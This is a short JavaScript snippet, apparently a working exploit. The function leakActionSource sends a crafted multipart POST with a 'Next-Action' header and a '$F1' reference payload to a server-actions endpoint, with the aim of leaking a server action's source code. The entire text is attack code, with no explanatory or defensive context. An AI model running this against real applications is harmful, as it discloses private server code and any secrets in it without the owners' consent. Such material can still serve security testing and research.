async function leakActionSource(baseUrl, actionId) {
  const body = '------B\r\nContent-Disposition: form-data; name="0"\r\n\r\n["$F1"]\r\n------B\r\nContent-Disposition: form-data; name="1"\r\n\r\n{"id":"' + actionId + '","bound":null}\r\n------B--';
  const res = await fetch(baseUrl + "/", {
    method: "POST",
    headers: { "Next-Action": actionId, "Content-Type": "multipart/form-data; boundary=----B" },
    body
  });
  return res.text();
}
